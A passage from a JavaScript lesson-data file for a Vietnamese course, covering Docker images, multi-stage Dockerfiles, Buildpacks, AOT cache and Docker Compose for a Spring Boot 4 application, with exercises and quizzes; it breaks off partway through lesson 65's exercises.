(function () {
  const { J, h, h3, p, ul, ol, code, note, tip, warn, table } = window.B;

  Object.assign(window.LESSONS, {

    /* ───────────────────────── BÀI 64 ───────────────────────── */
    64: {
      time: '140 phút', level: 'Nâng cao',
      goals: [
        'Hiểu container image là gì và vì sao Spring Boot dùng layered jar để image gọn, build nhanh',
        'Viết Dockerfile đa tầng đúng cách cho Spring Boot 4 / Java 25 (tách layer, chạy non-root)',
        'Dùng Cloud Native Buildpacks (spring-boot:build-image) khi không muốn tự viết Dockerfile',
        'Giảm thời gian khởi động bằng AOT cache của Java 25',
        'Áp dụng thực hành bảo mật cho image: không bí mật trong layer, tag bất biến, quét lỗ hổng, SBOM',
      ],
      blocks: [
        h('1. Container image: những khái niệm cần nắm'),
        ul([
          '<strong>Image</strong> là một gói chỉ-đọc gồm hệ thống file tối giản + ứng dụng + cấu hình khởi chạy; <strong>container</strong> là một tiến trình đang chạy từ image đó, bị cô lập khỏi phần còn lại của máy.',
          'Image gồm nhiều <strong>layer</strong> xếp chồng; Docker lưu cache từng layer. Nếu một layer không đổi, nó <em>không phải build lại</em> và <em>không phải tải lại</em>.',
          '<strong>Registry</strong> (Docker Hub, GitHub Container Registry, ECR, GAR…) là nơi lưu và phân phối image; image có <em>tên + tag</em> và một <em>digest</em> (băm nội dung, bất biến).',
          'Cùng một image chạy giống hệt trên máy bạn, máy CI và production: cấu hình khác nhau được đưa vào <em>bên ngoài</em> qua biến môi trường (bài 32).',
        ]),
        code(J`
Dockerfile ──docker build──► IMAGE (các layer, có tag/digest) ──docker push──► REGISTRY ──pull──► máy chạy ──► CONTAINER
`, { lang: 'text' }),
        warn('Một <code>fat jar</code> Spring Boot (một file jar chứa mọi thư viện) mà bỏ vào image bằng <code>COPY app.jar</code> sẽ tạo <strong>một layer khổng lồ</strong>: sửa một dòng code là phải build và đẩy lại cả 80 MB thư viện. Layered jar giải quyết đúng việc này.'),

        h('2. Layered jar'),
        p('Boot đóng gói jar thành các <strong>layer theo mức độ thay đổi</strong> (file <code>layers.idx</code> bên trong jar). Thứ tự cũng là thứ tự nên đưa vào image (ít đổi nhất ở dưới cùng):'),
        table(['Layer', 'Chứa', 'Tần suất đổi'], [
          ['<code>dependencies</code>', 'Thư viện đã phát hành (không phải SNAPSHOT)', 'Hiếm (khi nâng phiên bản)'],
          ['<code>spring-boot-loader</code>', 'Lớp nạp của Spring Boot', 'Hiếm'],
          ['<code>snapshot-dependencies</code>', 'Thư viện phiên bản SNAPSHOT', 'Thỉnh thoảng'],
          ['<code>application</code>', 'Class và tài nguyên của <strong>bạn</strong>', '<strong>Mỗi commit</strong>'],
        ]),
        p('Công cụ <code>tools</code> jarmode trích xuất các layer ra thư mục:'),
        code(J`
java -Djarmode=tools -jar my-app.jar help               # các lệnh: extract, list-layers, sbom, help
java -Djarmode=tools -jar my-app.jar list-layers        # xem các layer
java -Djarmode=tools -jar my-app.jar extract --layers --destination extracted
`, { lang: 'bash' }),

        h('3. Dockerfile đa tầng (multi-stage)'),
        p('Đây là Dockerfile theo hướng dẫn chính thức của Spring Boot 4.2 (đã chuyển sang Java 25):'),
        code(J`
# --- Giai đoạn 1: trích xuất layer trong một container tạm ---
FROM bellsoft/liberica-openjre-debian:25-cds AS builder
WORKDIR /builder
ARG JAR_FILE=target/*.jar
COPY §{JAR_FILE} application.jar
RUN java -Djarmode=tools -jar application.jar extract --layers --destination extracted

# --- Giai đoạn 2: image chạy thật, chỉ chép các layer ---
FROM bellsoft/liberica-openjre-debian:25-cds
WORKDIR /application
COPY --from=builder /builder/extracted/dependencies/ ./
COPY --from=builder /builder/extracted/spring-boot-loader/ ./
COPY --from=builder /builder/extracted/snapshot-dependencies/ ./
COPY --from=builder /builder/extracted/application/ ./
ENTRYPOINT ["java", "-jar", "application.jar"]
`, { lang: 'dockerfile', title: 'Dockerfile' }),
        code(J`
./mvnw -B package -DskipTests
docker build -t library-api:dev .
docker run --rm -p 8080:8080 -e SPRING_PROFILES_ACTIVE=dev library-api:dev
`, { lang: 'bash' }),
        ul([
          '<strong>Thứ tự <code>COPY</code> quan trọng:</strong> layer ít đổi đặt trước, <code>application</code> đặt cuối. Khi chỉ code của bạn đổi, Docker dùng lại cache của ba layer đầu: build và đẩy image chỉ mất vài giây và vài MB.',
          '<strong>Chỉ cần JRE</strong> (không cần JDK) ở image chạy: nhỏ hơn và ít bề mặt tấn công hơn. Tài liệu Boot dùng <code>bellsoft/liberica-openjre-debian:25-cds</code> (đã kèm dữ liệu CDS); bạn có thể dùng JRE của nhà phân phối khác (ví dụ Eclipse Temurin) nếu muốn, nhưng hãy giữ <em>cùng một JVM</em> ở mọi giai đoạn khi dùng AOT cache (mục 5).',
          '<strong>Lệnh khởi chạy là <code>java -jar application.jar</code></strong> trên thư mục đã trích xuất (không còn nested jar): khởi động nhanh hơn và thân thiện với AOT cache/CDS.',
          '<strong>Đặt <code>.dockerignore</code></strong> (<code>target/</code> trừ jar cần dùng, <code>.git</code>, <code>.idea</code>, <code>*.md</code>, <code>.env</code>) để ngữ cảnh build nhỏ và không lọt bí mật vào image.',
        ]),
        h3('Chạy bằng người dùng không phải root'),
        p('Tài liệu Dockerfile của Boot không thêm <code>USER</code>, nhưng đó là thực hành bảo mật cơ bản: nếu kẻ tấn công chiếm được ứng dụng, họ không nên là root trong container.'),
        code(J`
FROM bellsoft/liberica-openjre-debian:25-cds
RUN groupadd --system app && useradd --system --gid app --no-create-home app     # tạo người dùng không đặc quyền
WORKDIR /application
COPY --from=builder --chown=app:app /builder/extracted/dependencies/ ./
COPY --from=builder --chown=app:app /builder/extracted/spring-boot-loader/ ./
COPY --from=builder --chown=app:app /builder/extracted/snapshot-dependencies/ ./
COPY --from=builder --chown=app:app /builder/extracted/application/ ./
USER app
EXPOSE 8080
ENTRYPOINT ["java", "-jar", "application.jar"]
`, { lang: 'dockerfile' }),
        h3('Build jar ngay trong Docker (không cần Java trên máy build)'),
        code(J`
# Giai đoạn 0: biên dịch bằng JDK; cache thư viện Maven giữa các lần build
FROM eclipse-temurin:25-jdk AS build
WORKDIR /src
COPY .mvn/ .mvn/
COPY mvnw pom.xml ./
RUN --mount=type=cache,target=/root/.m2 ./mvnw -B dependency:go-offline
COPY src/ src/
RUN --mount=type=cache,target=/root/.m2 ./mvnw -B package -DskipTests

# rồi tiếp các giai đoạn "builder" và "runtime" như trên, với: COPY --from=build /src/target/*.jar application.jar
`, { lang: 'dockerfile', title: 'Giai đoạn biên dịch (tuỳ chọn)' }),
        note('Trong pipeline CI (bài 66) thường build jar và chạy test bằng Maven <em>trước</em>, rồi chỉ <code>COPY</code> jar vào image: test chạy với Testcontainers ngay trên runner, không phải bên trong <code>docker build</code>. Chọn cách phù hợp với quy trình của đội.'),

        h('4. Cloud Native Buildpacks: không cần viết Dockerfile'),
        code(J`
./mvnw -B spring-boot:build-image
# → docker.io/library/library-api:0.0.1-SNAPSHOT  (tên mặc định: artifactId:version)

./mvnw -B spring-boot:build-image -Dspring-boot.build-image.imageName=ghcr.io/acme/library-api:1.0.0
`, { lang: 'bash' }),
        ul([
          '<strong>Buildpacks</strong> tự phát hiện ứng dụng Java, chọn JRE phù hợp, tối ưu layer và cấu hình bộ nhớ lúc chạy. Cần <strong>Docker daemon</strong> đang chạy trên máy build.',
          'Mặc định ở Boot 4.2: builder <code>paketobuildpacks/ubuntu-resolute-builder:latest</code> và run image <code>paketobuildpacks/ubuntu-resolute-run-tiny:latest</code> (rất nhỏ, <em>không có shell</em>). Đổi bằng <code>spring-boot.build-image.builder</code> / <code>.runImage</code>; <code>pullPolicy</code> mặc định <code>ALWAYS</code>.',
          '<strong>Image chạy bằng người dùng không phải root</strong> theo thiết kế (theo đặc tả CNB).',
          '<code>devtools</code> và <code>spring-boot-docker-compose</code> mặc định <strong>bị loại</strong> khỏi image (<code>excludeDevtools</code>, <code>excludeDockerCompose</code>).',
        ]),
        code(J`
<plugin>
  <groupId>org.springframework.boot</groupId>
  <artifactId>spring-boot-maven-plugin</artifactId>
  <configuration>
    <image>
      <name>ghcr.io/acme/library-api:§{project.version}</name>
      <env>
        <BP_JVM_VERSION>25</BP_JVM_VERSION>                   <!-- chọn phiên bản JRE cài vào image -->
      </env>
    </image>
  </configuration>
  <executions>
    <execution>
      <goals><goal>build-image-no-fork</goal></goals>         <!-- gắn vào phase package (không dùng goal build-image) -->
      <phase>package</phase>
    </execution>
  </executions>
</plugin>
`, { lang: 'xml', title: 'Cấu hình trong pom.xml' }),
        table(['', 'Dockerfile tự viết', 'Buildpacks'], [
          ['Kiểm soát', 'Toàn quyền từng dòng', 'Theo quy ước; tuỳ biến qua biến môi trường <code>BP_*</code>'],
          ['Công sức', 'Phải viết và bảo trì', 'Gần như không'],
          ['Cập nhật bản vá OS/JRE', 'Tự làm (đổi base image, build lại)', 'Build lại là nhận builder/run image mới nhất'],
          ['Kích thước & bảo mật', 'Tuỳ bạn', 'Run image tối giản, non-root mặc định, có SBOM'],
          ['Hợp với', 'Cần tuỳ biến sâu, quen Docker', 'Đội muốn chuẩn hoá nhanh, ít bảo trì'],
        ]),
        note('Danh sách đầy đủ biến <code>BP_*</code>/<code>BPL_*</code> (kể cả cấu hình bộ nhớ lúc chạy) nằm ở tài liệu của <em>Paketo Spring Boot buildpack</em>, không nằm ở tài liệu Spring Boot. Cũng chú ý: run image <code>tiny</code> không có shell nên không <code>docker exec -it … sh</code> được (bài 63 hướng dẫn container chẩn đoán).'),

        h('5. AOT cache: khởi động nhanh hơn với Java 25'),
        p('<strong>AOT cache</strong> (JEP 483) là tính năng của JVM giúp <em>giảm thời gian khởi động và bộ nhớ</em> bằng cách lưu sẵn kết quả nạp và liên kết class từ một lần chạy huấn luyện. Spring Boot hỗ trợ cho <strong>Java 25 trở lên</strong> và khuyến nghị dùng thay cho CDS cũ.'),
        code(J`
# Thêm vào Dockerfile, sau các lệnh COPY và TRƯỚC ENTRYPOINT:
RUN java -XX:AOTCacheOutput=app.aot -Dspring.context.exit=onRefresh -jar application.jar    # chạy huấn luyện, ghi cache
ENTRYPOINT ["java", "-XX:AOTCache=app.aot", "-jar", "application.jar"]                      # dùng cache lúc chạy thật
`, { lang: 'dockerfile', title: 'AOT cache trong Dockerfile' }),
        ul([
          '<code>-Dspring.context.exit=onRefresh</code> khởi động ứng dụng tới khi ngữ cảnh Spring sẵn sàng rồi <strong>thoát</strong>: chạy huấn luyện mà không nhận request.',
          '<strong>Cache chỉ có tác dụng khi</strong>: dùng <em>đúng cùng JVM</em> đã tạo ra nó (nên hai giai đoạn phải dùng cùng base image), ứng dụng chưa thay đổi, và ứng dụng ở <em>dạng đã trích xuất</em> (không phải fat jar).',
          '<strong>Cạm bẫy của chạy huấn luyện:</strong> nếu code kết nối DB hay dịch vụ ngoài <em>trước</em> khi vòng đời Spring bắt đầu thì bước huấn luyện lúc build có thể thất bại; cần cấu hình để tắt các tương tác đó trong lúc huấn luyện.',
          'Với Buildpacks (Java 25+): đặt biến build <code>BP_JVM_AOTCACHE_ENABLED=true</code> trong <code>&lt;image&gt;&lt;env&gt;</code>; buildpack tự chạy huấn luyện và lưu cache vào image (biến <code>TRAINING_RUN_JAVA_TOOL_OPTIONS</code> chỉnh JVM option cho riêng lần huấn luyện).',
          'Tài liệu chỉ nói định tính "giảm thời gian khởi động và bộ nhớ", không đưa con số: <strong>hãy tự đo</strong> trên ứng dụng của bạn (dự án cuối giai đoạn có bảng so sánh).',
        ]),
        note('Với Java 24 trở xuống hoặc khi cần tương thích ngược, có phương án CDS: huấn luyện bằng <code>-XX:ArchiveClassesAtExit=application.jsa</code> rồi chạy với <code>-XX:SharedArchiveFile=application.jsa</code>. Nhưng với Java 25, tài liệu khuyến nghị AOT cache.'),

        h('6. Bảo mật và vệ sinh image'),
        table(['Thực hành', 'Lý do'], [
          ['<strong>Không đưa bí mật vào image</strong>: đừng <code>COPY .env</code>, đừng <code>ENV PASSWORD=…</code>, đừng <code>ARG TOKEN</code> rồi dùng trong <code>RUN</code>', 'Mọi layer đều đọc lại được (<code>docker history</code>, pull về mở ra); bí mật bị "đóng băng" trong image vĩnh viễn. Truyền bí mật lúc <em>chạy</em> (bài 32, 67); lúc build dùng <code>RUN --mount=type=secret</code>'],
          ['<strong>Non-root</strong>, hệ thống file chỉ-đọc nếu được (<code>--read-only</code>, bài 67)', 'Giảm thiệt hại khi ứng dụng bị chiếm quyền'],
          ['<strong>Tag bất biến</strong> (<code>1.4.2</code>, <code>git-sha</code>); triển khai bằng <strong>digest</strong> khi cần chắc chắn; không dùng <code>latest</code> cho production', '<code>latest</code> trỏ tới thứ khác nhau theo thời gian: không biết đang chạy bản nào, rollback khó'],
          ['<strong>Ghim base image</strong> (phiên bản cụ thể, tốt hơn là digest) và cập nhật chủ động (Dependabot, bài 66)', 'Build lặp lại được; vẫn nhận bản vá bảo mật'],
          ['<strong>Quét lỗ hổng</strong> image (Trivy, Grype…) trong CI', 'Phát hiện CVE ở OS và thư viện trước khi triển khai (bài 66)'],
          ['<strong>SBOM</strong>: <code>java -Djarmode=tools -jar app.jar sbom</code> hoặc do buildpack sinh', 'Biết chính xác image chứa thành phần nào khi có CVE mới'],
          ['<strong>Image nhỏ</strong> (JRE thay vì JDK, run image tối giản)', 'Ít gói hơn = ít lỗ hổng hơn, kéo/đẩy nhanh hơn'],
          ['<strong>Một tiến trình, log ra stdout, nhận SIGTERM</strong> (<code>ENTRYPOINT</code> dạng mảng, không bọc <code>sh -c</code>)', 'Graceful shutdown (bài 67) cần tín hiệu tới được JVM; log tập trung (bài 37, 62)'],
        ]),
        warn('<code>ENTRYPOINT java -jar app.jar</code> (dạng chuỗi shell) hoặc bọc trong <code>sh -c</code> khiến <code>sh</code> là PID 1 và <strong>không chuyển tín hiệu SIGTERM</strong> cho Java: container bị "giết cứng" sau thời gian chờ, mất graceful shutdown. Dùng dạng mảng <code>["java", "-jar", "…"]</code>. Nếu cần biến shell, dùng <code>exec java …</code>.'),
        code(J`
docker history library-api:dev                    # xem từng layer và lệnh tạo ra nó (bí mật có lọt vào không?)
docker image ls library-api                       # kích thước image
docker scout quickview library-api:dev            # (hoặc: trivy image library-api:dev) quét lỗ hổng
`, { lang: 'bash' }),
      ],
      summary: [
        'Image gồm các layer có cache; fat jar trong một layer làm mỗi commit tốn cả image: dùng layered jar (<code>dependencies</code> → <code>spring-boot-loader</code> → <code>snapshot-dependencies</code> → <code>application</code>).',
        'Dockerfile đa tầng: <code>java -Djarmode=tools -jar … extract --layers</code>, chỉ JRE ở image chạy, <code>ENTRYPOINT</code> dạng mảng, non-root, <code>.dockerignore</code>.',
        'Buildpacks (<code>spring-boot:build-image</code>): không cần Dockerfile, non-root mặc định, builder/run image mặc định của Boot 4.2; <code>BP_JVM_VERSION</code>.',
        'AOT cache (Java 25): huấn luyện bằng <code>-XX:AOTCacheOutput</code> + <code>-Dspring.context.exit=onRefresh</code>, chạy với <code>-XX:AOTCache</code>; cùng JVM, dạng đã trích xuất; hãy đo.',
        'Bảo mật image: không bí mật trong layer, tag bất biến, quét lỗ hổng, SBOM, image nhỏ, nhận SIGTERM.',
      ],
      exercises: [
        { title: 'Dockerfile cho Library API', desc: 'Viết Dockerfile đa tầng theo mẫu, build và chạy. Đổi một dòng trong controller, build lại và quan sát layer nào được dùng lại từ cache (<code>CACHED</code>) và layer nào build lại.', hint: 'So sánh với việc <code>COPY</code> cả fat jar: thời gian build và dung lượng đẩy lên registry.' },
        { title: 'Non-root và .dockerignore', desc: 'Thêm người dùng không đặc quyền và <code>.dockerignore</code>. Xác nhận bằng <code>docker run --rm library-api:dev id</code> (hoặc xem tiến trình) rằng ứng dụng không chạy bằng root.', hint: 'Chú ý quyền ghi thư mục tạm của Tomcat khi hệ thống file bị chỉ-đọc (bài 67).' },
        { title: 'Buildpacks so với Dockerfile', desc: 'Build thêm bằng <code>spring-boot:build-image</code>. Lập bảng so sánh: thời gian build lần đầu/lần sau, kích thước image, người dùng chạy, có shell hay không, lệnh khởi chạy.', hint: '<code>docker image ls</code>, <code>docker inspect --format "{{.Config.User}}"</code>.' },
        { title: 'AOT cache', desc: 'Thêm bước huấn luyện AOT cache vào Dockerfile. Đo thời gian khởi động (dòng "Started … in … seconds") trước và sau, chạy 5 lần mỗi cấu hình và ghi trung bình. Thử đổi base image giữa hai giai đoạn để thấy cache không còn tác dụng.', hint: 'Chạy với cùng giới hạn CPU (<code>--cpus</code>) để so sánh công bằng.' },
        { title: 'Săn bí mật trong image', desc: 'Cố tình <code>ENV DB_PASSWORD=secret</code> rồi build; dùng <code>docker history --no-trunc</code> và <code>docker inspect</code> để thấy mật khẩu lộ. Sửa bằng cách truyền lúc chạy và kiểm tra lại.', hint: 'Đây là lỗi nghiêm trọng nhất khi đẩy image lên registry công khai.' },
      ],
      quiz: [
        { q: 'Vì sao layered jar giúp build/đẩy image nhanh hơn?', options: ['Vì nén tốt hơn', 'Thư viện (ít đổi) nằm ở layer riêng được cache; mỗi commit chỉ build lại layer <code>application</code> nhỏ', 'Vì bỏ được JVM', 'Vì không cần Docker'], answer: 1, explain: 'Docker dùng lại các layer không đổi, nên phần lớn dung lượng không phải xử lý lại.' },
        { q: 'AOT cache của Java 25 chỉ có tác dụng khi?', options: ['Dùng bất kỳ JVM nào', 'Dùng đúng cùng JVM đã sinh ra nó, ứng dụng chưa đổi và ở dạng đã trích xuất', 'Ứng dụng là fat jar', 'Tắt graceful shutdown'], answer: 1, explain: 'Cache gắn với JVM và nội dung ứng dụng; fat jar thì không có tác dụng.' },
        { q: 'Vì sao <code>ENV PASSWORD=…</code> trong Dockerfile là nguy hiểm?', options: ['Chậm build', 'Giá trị nằm vĩnh viễn trong layer; ai có image đều đọc được', 'Docker cấm', 'Làm image lớn'], answer: 1, explain: 'Bí mật phải được truyền lúc chạy, không đóng gói vào image.' },
        { q: 'Vì sao nên dùng <code>ENTRYPOINT ["java", "-jar", "app.jar"]</code> dạng mảng?', options: ['Cú pháp ngắn hơn', 'JVM nhận trực tiếp SIGTERM nên graceful shutdown hoạt động; dạng shell biến <code>sh</code> thành PID 1 và chặn tín hiệu', 'Để chạy nhanh hơn', 'Bắt buộc theo Docker'], answer: 1, explain: 'Không có SIGTERM tới JVM thì container bị giết cứng sau thời gian chờ.' },
      ],
    },

    /* ───────────────────────── BÀI 65 ───────────────────────── */
    65: {
      time: '110 phút', level: 'Nâng cao',
      goals: [
        'Dựng toàn bộ hệ thống Library (ứng dụng + PostgreSQL + Redis + Kafka + Keycloak) bằng một file Compose',
        'Dùng healthcheck, depends_on, network, volume, profile, biến môi trường đúng cách',
        'Dùng hỗ trợ Docker Compose của Spring Boot khi phát triển (spring-boot-docker-compose)',
        'Phân biệt Compose cho dev, cho test (Testcontainers) và cho production',
      ],
      blocks: [
        h('1. Compose: mô tả cả hệ thống bằng một file'),
        p('Ứng dụng của bạn đã cần PostgreSQL, Redis, Kafka, Keycloak, isbn-service… Chạy từng cái bằng <code>docker run</code> dài dòng sẽ không ai nhớ nổi. <strong>Docker Compose</strong> mô tả tất cả trong một file <code>compose.yaml</code> để cả đội dựng cùng một môi trường bằng một lệnh.'),
        code(J`
services:
  postgres:
    image: postgres:17
    environment:
      POSTGRES_DB: library
      POSTGRES_USER: library
      POSTGRES_PASSWORD: §{POSTGRES_PASSWORD:-dev}           # lấy từ biến môi trường / file .env, mặc định "dev" chỉ để học
    ports:
      - "127.0.0.1:5432:5432"                                  # CHỈ mở cho máy bạn, không mở ra mạng
    volumes:
      - pgdata:/var/lib/postgresql/data                        # dữ liệu sống sót khi xoá container
    healthcheck:
      test: ["CMD-SHELL", "pg_isready -U library -d library"]
      interval: 5s
      timeout: 3s
      retries: 10

  redis:
    image: redis:7-alpine
    ports: ["127.0.0.1:6379:6379"]
    healthcheck:
      test: ["CMD", "redis-cli", "ping"]
      interval: 5s
      retries: 10

  keycloak:
    image: quay.io/keycloak/keycloak:26.8.2
    command: start-dev --import-realm
    environment:
      KC_BOOTSTRAP_ADMIN_USERNAME: admin
      KC_BOOTSTRAP_ADMIN_PASSWORD: admin
    ports: ["127.0.0.1:8081:8080"]
    volumes:
      - ./keycloak/import:/opt/keycloak/data/import

  library-api:
    build: .                                                   # hoặc image: ghcr.io/acme/library-api:1.0.0
    depends_on:
      postgres: { condition: service_healthy }                 # chờ DB SẴN SÀNG, không chỉ "đã khởi động"
      redis:    { condition: service_healthy }
    environment:
      SPRING_PROFILES_ACTIVE: dev
      SPRING_DATASOURCE_URL: jdbc:postgresql://postgres:5432/library      # "postgres" là TÊN dịch vụ
      SPRING_DATASOURCE_USERNAME: library
      SPRING_DATASOURCE_PASSWORD: §{POSTGRES_PASSWORD:-dev}
      SPRING_DATA_REDIS_HOST: redis
      SPRING_SECURITY_OAUTH2_RESOURCESERVER_JWT_ISSUER_URI: http://localhost:8081/realms/library
    ports: ["8080:8080"]

volumes:
  pgdata:
`, { lang: 'yaml', title: 'compose.yaml' }),
        code(J`
docker compose up -d                  # dựng và chạy nền
docker compose ps                     # trạng thái (và health) từng dịch vụ
docker compose logs -f library-api    # theo dõi log một dịch vụ
docker compose up -d --build library-api     # build lại và khởi động lại CHỈ ứng dụng
docker compose down                   # dừng và xoá container (giữ volume)
docker compose down -v                # ... và xoá luôn volume (MẤT dữ liệu)
`, { lang: 'bash' }),
        ul([
          '<strong>Tên dịch vụ là tên máy trong mạng Compose</strong>: ứng dụng gọi <code>postgres:5432</code>, <code>redis</code>, không phải <code>localhost</code> (bài 62). Ngược lại, từ máy bạn thì dùng <code>localhost</code> + cổng đã <em>publish</em>.',
          '<strong><code>depends_on</code> với <code>condition: service_healthy</code></strong> đợi dịch vụ phụ thuộc thật sự sẵn sàng (nhờ <code>healthcheck</code>). Chỉ <code>depends_on</code> trơn chỉ đợi container <em>bắt đầu</em>, ứng dụng vẫn có thể khởi động trước khi DB nhận kết nối.',
          '<strong>Biến môi trường ánh xạ vào thuộc tính Spring</strong> (bài 32): <code>SPRING_DATASOURCE_URL</code> ↔ <code>spring.datasource.url</code>. Không cần sửa file cấu hình trong image.',
          '<strong>Volume có tên</strong> (<code>pgdata</code>) giữ dữ liệu database qua các lần <code>down</code>/<code>up</code>; <code>down -v</code> xoá chúng.',
          '<strong>Chỉ publish cổng cần thiết</strong> và gắn <code>127.0.0.1:</code> cho các dịch vụ hạ tầng: DB/Redis/Kafka mở ra mạng là lỗi bảo mật kinh điển.',
        ]),
        warn('Mật khẩu như <code>admin</code>, <code>dev</code> trong ví dụ <strong>chỉ để học trên máy cá nhân</strong>. Với môi trường dùng chung, đặt bí mật qua file <code>.env</code> (thêm vào <code>.gitignore</code>, bài 25), Docker secrets hoặc kho bí mật; không bao giờ commit.'),

        h('3. Healthcheck, restart và giới hạn tài nguyên'),
        code(J`
  library-api:
    …
    restart: unless-stopped                       # tự khởi động lại khi sập (không áp dụng nếu bạn tự docker stop)
    deploy:
      resources:
        limits: { cpus: "1.0", memory: 768M }     # giới hạn tài nguyên (tham gia JVM: bài 21, MaxRAMPercentage)
    healthcheck:
      test: ["CMD", "wget", "-qO-", "http://localhost:8080/actuator/health/readiness"]
      interval: 10s
      timeout: 3s
      retries: 6
      start_period: 40s                           # cho ứng dụng thời gian khởi động trước khi tính lần thất bại
`, { lang: 'yaml' }),
        note('Healthcheck dạng <code>wget</code>/<code>curl</code> <strong>cần có công cụ đó trong image</strong>. Run image tối giản của Buildpacks (<code>run-tiny</code>) không có shell hay <code>wget</code>, nên không dùng được cách này: ở Compose hãy dùng image runtime có công cụ (hoặc bỏ healthcheck cho ứng dụng và dựa vào log), còn ở Kubernetes dùng probe HTTP do kubelet thực hiện (bài 67) nên không cần công cụ trong image.'),

        h('4. Spring Boot Docker Compose support (khi phát triển)'),
        p('Thay vì tự <code>docker compose up</code> rồi cấu hình URL, bạn để Spring Boot lo khi chạy ứng dụng từ IDE/Maven:'),
        code(J`
<dependency>
  <groupId>org.springframework.boot</groupId>
  <artifactId>spring-boot-docker-compose</artifactId>
  <optional>true</optional>
</dependency>
`, { lang: 'xml' }),
        ul([
          'Khi ứng dụng khởi động, Boot tìm <code>compose.yaml</code> ở thư mục làm việc và chạy <code>docker compose up</code>; sau đó <strong>tự tạo các "service connection"</strong> từ các container (nhận diện theo <em>tên image</em>: <code>postgres</code>, <code>redis</code>, <code>mongo</code>, …) và cấu hình <code>spring.datasource.*</code>, <code>spring.data.redis.*</code> bằng đúng cổng đã ánh xạ. Bạn không phải viết URL.',
          'Khi ứng dụng dừng, Boot gọi <code>docker compose stop</code>. Nếu các dịch vụ <em>đã chạy sẵn</em> thì Boot chỉ tạo kết nối và không dừng chúng.',
          'Tuỳ chỉnh bằng <code>spring.docker.compose.*</code>: <code>file</code> (đường dẫn Compose), <code>lifecycle-management</code> (<code>none</code>, <code>start-only</code>, <code>start-and-stop</code>), <code>skip.in-tests</code> (mặc định bỏ qua khi chạy test)… (đối chiếu tài liệu Boot 4.2 cho danh sách đầy đủ).',
          'Cần <code>docker</code> và <code>docker compose</code> trong PATH (Compose 2.2.0 trở lên).',
          '<strong>Chỉ dành cho phát triển:</strong> dependency này bị loại khỏi jar đóng gói theo mặc định (và khỏi image buildpacks). Production không dùng.',
        ]),
        table(['Mục đích', 'Công cụ', 'Vòng đời'], [
          ['<strong>Phát triển</strong> hằng ngày trong IDE', '<code>spring-boot-docker-compose</code> (hoặc <code>docker compose up -d</code> thủ công)', 'Bạn điều khiển; dữ liệu giữ lại (volume)'],
          ['<strong>Test tự động</strong> (CI, máy dev)', 'Testcontainers (bài 46)', 'Mỗi lần chạy test; dữ liệu sạch; container biến mất'],
          ['<strong>Chạy thử cả hệ thống</strong> (demo, test e2e)', 'Compose đầy đủ gồm cả ứng dụng', 'Dựng bằng một lệnh, huỷ bằng một lệnh'],
          ['<strong>Production</strong>', 'Kubernetes / nền tảng đám mây (bài 67, 69); Compose chỉ cho hệ thống rất nhỏ trên một máy', 'Do nền tảng điều phối'],
        ]),

        h('5. Tổ chức nhiều môi trường và nhiều thành phần'),
        code(J`
# Gộp nhiều file: nền + chồng thêm
docker compose -f compose.yaml -f compose.observability.yaml up -d       # bài 62: thêm Prometheus/Grafana/Loki

# Profile: chỉ bật một số dịch vụ khi cần
services:
  kafka:
    image: apache/kafka:latest
    profiles: ["events"]                          # chỉ chạy khi:  docker compose --profile events up -d
`, { lang: 'yaml' }),
        ul([
          '<strong><code>.env</code></strong>: Compose tự nạp file <code>.env</code> cùng thư mục để thay thế biến <code>${TÊN}</code> trong file; đặt giá trị dùng chung không bí mật ở đây, bí mật thật ở nơi an toàn.',
          '<strong>Tách theo mối quan tâm</strong>: <code>compose.yaml</code> (hạ tầng chung), <code>compose.observability.yaml</code> (quan sát), <code>compose.override.yaml</code> (tuỳ biến cá nhân, được tự gộp, đưa vào <code>.gitignore</code> nếu riêng tư).',
          '<strong>Bí mật bằng file</strong>: mount thành file và đọc bằng <code>spring.config.import=optional:configtree:/run/secrets/</code> (bài 32, 67): an toàn hơn biến môi trường vì không lộ qua <code>docker inspect</code>/danh sách tiến trình.',
          '<strong>Ghim phiên bản image</strong> (<code>postgres:17</code>, không <code>latest</code>) để mọi người cùng một môi trường; nâng phiên bản là một thay đổi có chủ đích (PR).',
          '<strong>Dữ liệu mẫu</strong> cho dev: dùng migration Flyway profile <code>dev</code> hoặc script nạp, không đặt dữ liệu thật vào repo.',
        ]),
        tip('Quy tắc: <strong>Compose giúp bạn tái lập môi trường</strong>, không phải một "bản sao nhỏ của production". Đừng cố làm Compose chạy giống hệt cách production vận hành (autoscaling, rolling update, chính sách mạng): đó là việc của Kubernetes/nền tảng; hãy dùng Compose để phát triển, demo và test hệ thống.'),
      ],
      summary: [
        'Compose mô tả cả hệ thống (ứng dụng + hạ tầng) trong <code>compose.yaml</code>: dựng/huỷ bằng một lệnh.',
        'Tên dịch vụ là tên máy trong mạng; <code>healthcheck</code> + <code>depends_on: service_healthy</code> để thứ tự khởi động đúng; chỉ publish cổng cần thiết, gắn <code>127.0.0.1</code>.',
        'Biến môi trường ánh xạ thuộc tính Spring; volume có tên giữ dữ liệu; bí mật không commit.',
        '<code>spring-boot-docker-compose</code> cho phát triển: tự <code>up</code>, tự tạo service connection, tự <code>stop</code>; không dùng ở production.',
        'Dev: Compose; test: Testcontainers; production: Kubernetes/nền tảng.',
      ],
      exercises: [
        { title: 'Dựng toàn bộ hệ thống', desc: 'Viết <code>compose.yaml</code> với PostgreSQL, Redis, Keycloak và Library API (build từ Dockerfile bài 64). Dùng healthcheck và <code>depends_on: service_healthy</code>. Chạy <code>docker compose up -d</code> và gọi API bằng token lấy từ Keycloak (bài 49).', hint: 'Nhớ đặt <code>issuer-uri</code> khớp với địa chỉ mà bạn dùng để xin token (bài 49).' },
        { title: 'Thứ tự khởi động', desc: 'Bỏ <code>condition: service_healthy</code> (chỉ <code>depends_on</code> trơn), khởi động lại cả hệ thống và quan sát ứng dụng báo lỗi kết nối DB lúc đầu. Khôi phục điều kiện và so sánh.', hint: 'Có thể thêm <code>spring.datasource.hikari.initialization-fail-timeout</code> hoặc retry, nhưng healthcheck là giải pháp đúng cho Compose.' },
        { title: 'Spring Boot Docker Compose', desc: 'Thêm <code>spring-boot-docker-compose</code>, xoá cấu hình datasource khỏi <code>application.yml</code> cho profile dev và để Boot tự nối với PostgreSQL trong <code>compose.yaml</code>. Chạy ứng dụng từ IDE, kiểm tra container tự được dựng, rồi dừng và xem chúng được <code>stop</code>.', hint: 'Thử <code>spring.docker.compose.lifecycle-management=start-only</code> để giữ container chạy.' },
